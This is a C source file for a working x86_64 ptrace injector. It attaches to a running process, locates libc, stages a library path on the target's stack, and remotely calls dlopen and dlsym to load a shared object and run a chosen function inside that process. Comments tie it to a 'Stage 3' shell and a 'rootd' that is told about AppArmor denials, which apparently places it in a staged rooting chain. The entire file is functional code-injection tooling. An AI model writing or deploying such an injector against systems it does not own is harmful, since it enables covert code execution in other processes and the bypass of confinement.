/*
 * Safe x86_64 ptrace dlopen/dlsym/call injector for Stage 3 CarWith shell.
 * Resolves libc base robustly from /proc/<pid>/maps (subtracting p_offset)
 * and restores all saved registers cleanly on exit or error.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ptrace.h>
#include <sys/types.h>
#include <sys/user.h>
#include <sys/wait.h>
#include <unistd.h>
#include <dlfcn.h>

static int find_libc_base(pid_t pid, uintptr_t *base_out) {
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/maps", (int)pid);
    FILE *fp = fopen(path, "r");
    if (!fp) {
        perror("fopen /proc/pid/maps");
        return -1;
    }
    char line[512];
    int found = 0;
    while (fgets(line, sizeof(line), fp)) {
        if (!strstr(line, "libc.so.6") && !strstr(line, "/libc-")) continue;
        unsigned long long start = 0, end = 0, offset = 0;
        char perms[8] = {0};
        if (sscanf(line, "%llx-%llx %7s %llx", &start, &end, perms, &offset) == 4) {
            if (offset == 0) {
                *base_out = (uintptr_t)start;
                found = 1;
                break;
            }
            if (!found) {
                *base_out = (uintptr_t)(start - offset);
                found = 1;
            }
        }
    }
    fclose(fp);
    return found ? 0 : -1;
}

static int write_mem(pid_t pid, uintptr_t addr, const void *buf, size_t len) {
    const uint8_t *src = (const uint8_t *)buf;
    size_t i = 0;
    while (i < len) {
        unsigned long word = 0;
        size_t chunk = len - i;
        if (chunk > sizeof(word)) chunk = sizeof(word);
        if (chunk < sizeof(word)) {
            errno = 0;
            word = (unsigned long)ptrace(PTRACE_PEEKDATA, pid, (void *)(addr + i), NULL);
            if (errno != 0) return -1;
        }
        memcpy(&word, src + i, chunk);
        if (ptrace(PTRACE_POKEDATA, pid, (void *)(addr + i), (void *)word) < 0) return -1;
        i += sizeof(word);
    }
    return 0;
}

static int read_cstr(pid_t pid, uintptr_t addr, char *out, size_t cap) {
    if (!addr || !cap) return -1;
    size_t pos = 0;
    while (pos + 1 < cap) {
        errno = 0;
        long w = ptrace(PTRACE_PEEKDATA, pid, (void *)(addr + pos), NULL);
        if (errno != 0) break;
        const char *p = (const char *)&w;
        for (size_t k = 0; k < sizeof(w) && pos + 1 < cap; ++k) {
            out[pos] = p[k];
            if (p[k] == '\0') return 0;
            ++pos;
        }
    }
    out[pos] = '\0';
    return 0;
}

static int find_libc_rx(pid_t pid, uintptr_t *rx_start_out, uintptr_t *rx_end_out) {
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/maps", (int)pid);
    FILE *fp = fopen(path, "r");
    if (!fp) return -1;
    char line[512];
    int found = 0;
    while (fgets(line, sizeof(line), fp)) {
        if (!strstr(line, "libc.so.6") && !strstr(line, "/libc-")) continue;
        unsigned long long start = 0, end = 0, offset = 0;
        char perms[8] = {0};
        if (sscanf(line, "%llx-%llx %7s %llx", &start, &end, perms, &offset) == 4 &&
            strchr(perms, 'x')) {
            *rx_start_out = (uintptr_t)start;
            *rx_end_out = (uintptr_t)end;
            found = 1;
            break;
        }
    }
    fclose(fp);
    return found ? 0 : -1;
}

static uintptr_t find_int3_gadget(pid_t pid, uintptr_t rx_start, uintptr_t rx_end) {
    for (uintptr_t addr = rx_start; addr + sizeof(long) <= rx_end && addr < rx_start + 0x40000ULL;
         addr += sizeof(long)) {
        errno = 0;
        long w = ptrace(PTRACE_PEEKTEXT, pid, (void *)addr, NULL);
        if (errno != 0) break;
        const uint8_t *b = (const uint8_t *)&w;
        for (size_t i = 0; i < sizeof(w); ++i) {
            if (b[i] == 0xCC) return addr + i;
        }
    }
    return 0;
}

static int call_remote4(pid_t pid, const struct user_regs_struct *orig,
                        uintptr_t ret_addr, uintptr_t fn_addr,
                        uint64_t rdi, uint64_t rsi, uint64_t rdx, uint64_t rcx,
                        uint64_t *rax_out) {
    struct user_regs_struct regs = *orig;
    /* Keep call stack cleanly below strings/red-zone, SysV 16-byte aligned before call */
    uintptr_t sp = (orig->rsp - 2048ULL) & ~0xFULL;
    sp -= 8ULL; /* so rsp % 16 == 8 upon function entry, SysV ABI compliant */
    uint64_t ret_trap = (uint64_t)ret_addr;
    if (write_mem(pid, sp, &ret_trap, sizeof(ret_trap)) < 0) {
        perror("write_mem ret_trap");
        return -1;
    }

    regs.rip = fn_addr;
    regs.rsp = sp;
    regs.rdi = rdi;
    regs.rsi = rsi;
    regs.rdx = rdx;
    regs.rcx = rcx;
    regs.orig_rax = (unsigned long long)-1;

    if (ptrace(PTRACE_SETREGS, pid, NULL, &regs) < 0) {
        perror("PTRACE_SETREGS call");
        return -1;
    }
    if (ptrace(PTRACE_CONT, pid, NULL, NULL) < 0) {
        perror("PTRACE_CONT");
        return -1;
    }

    for (;;) {
        int status = 0;
        pid_t w = waitpid(pid, &status, 0);
        if (w < 0) {
            if (errno == EINTR) continue;
            perror("waitpid");
            return -1;
        }
        if (WIFSTOPPED(status)) {
            int sig = WSTOPSIG(status);
            if (sig == SIGTRAP || sig == SIGSEGV) {
                struct user_regs_struct after;
                if (ptrace(PTRACE_GETREGS, pid, NULL, &after) < 0) return -1;
                if ((sig == SIGTRAP && (!ret_addr || after.rip == ret_addr + 1 || after.rip == ret_addr)) ||
                    (sig == SIGSEGV && after.rip == 0)) {
                    *rax_out = after.rax;
                    return 0;
                }
                fprintf(stderr, "ptrace_call: unexpected stop sig=%d rip=0x%llx rsp=0x%llx rax=0x%llx\n",
                        sig, (unsigned long long)after.rip,
                        (unsigned long long)after.rsp, (unsigned long long)after.rax);
                return -1;
            }
            fprintf(stderr, "ptrace_call: stopped by signal %d\n", sig);
            return -1;
        }
        if (WIFEXITED(status) || WIFSIGNALED(status)) {
            fprintf(stderr, "ptrace_call: target exited status=0x%x\n", status);
            return -1;
        }
    }
}

int main(int argc, char **argv) {
    if (argc < 7) {
        fprintf(stderr,
                "Usage: %s <pid> <dlopen_off_hex> <dlerror_off_hex> <dlsym_off_hex> <so_path> <sched_sym>\n",
                argv[0]);
        return 1;
    }
    pid_t pid = (pid_t)strtol(argv[1], NULL, 10);
    uintptr_t dlopen_off = (uintptr_t)strtoull(argv[2], NULL, 0);
    uintptr_t dlerror_off = (uintptr_t)strtoull(argv[3], NULL, 0);
    uintptr_t dlsym_off = (uintptr_t)strtoull(argv[4], NULL, 0);
    const char *so_path = argv[5];
    const char *sched_sym = argv[6];

    if (pid <= 1) {
        fprintf(stderr, "ptrace_call: invalid pid\n");
        return 1;
    }

    uintptr_t libc_base = 0;
    if (find_libc_base(pid, &libc_base) < 0) {
        fprintf(stderr, "ptrace_call: failed to find libc base in /proc/%d/maps\n", (int)pid);
        return 1;
    }

    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) < 0) {
        perror("PTRACE_ATTACH");
        return 1;
    }

    int attached = 1;
    int status = 0;
    while (waitpid(pid, &status, 0) < 0 && errno == EINTR) {}
    if (!WIFSTOPPED(status)) {
        fprintf(stderr, "ptrace_call: did not stop on attach\n");
        ptrace(PTRACE_DETACH, pid, NULL, NULL);
        return 1;
    }

    struct user_regs_struct orig;
    if (ptrace(PTRACE_GETREGS, pid, NULL, &orig) < 0) {
        perror("PTRACE_GETREGS orig");
        ptrace(PTRACE_DETACH, pid, NULL, NULL);
        return 1;
    }

    int rc = 1;
    uintptr_t rx_start = 0, rx_end = 0, ret_gadget = 0;
    if (find_libc_rx(pid, &rx_start, &rx_end) == 0) {
        ret_gadget = find_int3_gadget(pid, rx_start, rx_end);
    }

    /* Stage strings safely BELOW 128B red-zone and ABOVE sp (orig.rsp - 2048) */
    uintptr_t str_area = (orig.rsp - 768ULL) & ~0xFULL;
    uintptr_t so_addr = str_area;
    size_t so_len = strlen(so_path) + 1;
    uintptr_t sym_addr = (str_area + so_len + 15ULL) & ~0xFULL;
    size_t sym_len = strlen(sched_sym) + 1;
    if (so_len + sym_len + 32 > 512) {
        fprintf(stderr, "ptrace_call: paths too long\n");
        goto cleanup;
    }

    if (write_mem(pid, so_addr, so_path, so_len) < 0 ||
        write_mem(pid, sym_addr, sched_sym, sym_len) < 0) {
        fprintf(stderr, "ptrace_call: failed to stage strings\n");
        goto cleanup;
    }

    uint64_t handle = 0;
    if (call_remote4(pid, &orig, ret_gadget, libc_base + dlopen_off,
                     so_addr, (uint64_t)(RTLD_NOW | RTLD_LOCAL), 0, 0, &handle) < 0) {
        fprintf(stderr, "ptrace_call: remote dlopen trap failed\n");
        goto cleanup;
    }

    if (handle == 0) {
        uint64_t err_ptr = 0;
        char err_buf[256] = {0};
        if (call_remote4(pid, &orig, ret_gadget, libc_base + dlerror_off, 0, 0, 0, 0, &err_ptr) == 0 && err_ptr) {
            read_cstr(pid, (uintptr_t)err_ptr, err_buf, sizeof(err_buf));
        }
        fprintf(stderr, "ptrace_call: dlopen(%s) returned NULL: %s\n", so_path, err_buf);
        if (strstr(err_buf, "Permission denied") || strstr(err_buf, "failed to map") ||
            strstr(err_buf, "cannot open shared object file")) {
            rc = 2; /* signal to rootd that AppArmor/path permission denied */
        }
        goto cleanup;
    }

    uint64_t fn_ptr = 0;
    if (call_remote4(pid, &orig, ret_gadget, libc_base + dlsym_off,
                     handle, sym_addr, 0, 0, &fn_ptr) < 0 || fn_ptr == 0) {
        uint64_t err_ptr = 0;
        char err_buf[256] = {0};
        if (call_remote4(pid, &orig, ret_gadget, libc_base + dlerror_off, 0, 0, 0, 0, &err_ptr) == 0 && err_ptr) {
            read_cstr(pid, (uintptr_t)err_ptr, err_buf, sizeof(err_buf));
        }
        fprintf(stderr, "ptrace_call: dlsym(%s) failed (handle=0x%llx gadget=0x%llx): %s\n",
                sched_sym, (unsigned long long)handle, (unsigned long long)ret_gadget, err_buf);
        goto cleanup;
    }

    uint64_t sched_ret = 0;
    if (call_remote4(pid, &orig, ret_gadget, (uintptr_t)fn_ptr, 0, 0, 0, 0, &sched_ret) < 0) {
        fprintf(stderr, "ptrace_call: remote %s trap failed\n", sched_sym);
        goto cleanup;
    }

    printf("ptrace_call: handle=0x%llx fn=0x%llx ret=%llu\n",
           (unsigned long long)handle,
           (unsigned long long)fn_ptr,
           (unsigned long long)sched_ret);
    rc = (sched_ret != 0) ? 0 : 1;

cleanup:
    if (attached) {
        if (ptrace(PTRACE_SETREGS, pid, NULL, &orig) < 0) {
            perror("PTRACE_SETREGS restore");
        }
        if (ptrace(PTRACE_DETACH, pid, NULL, NULL) < 0) {
            perror("PTRACE_DETACH");
        }
    }
    return rc;
}
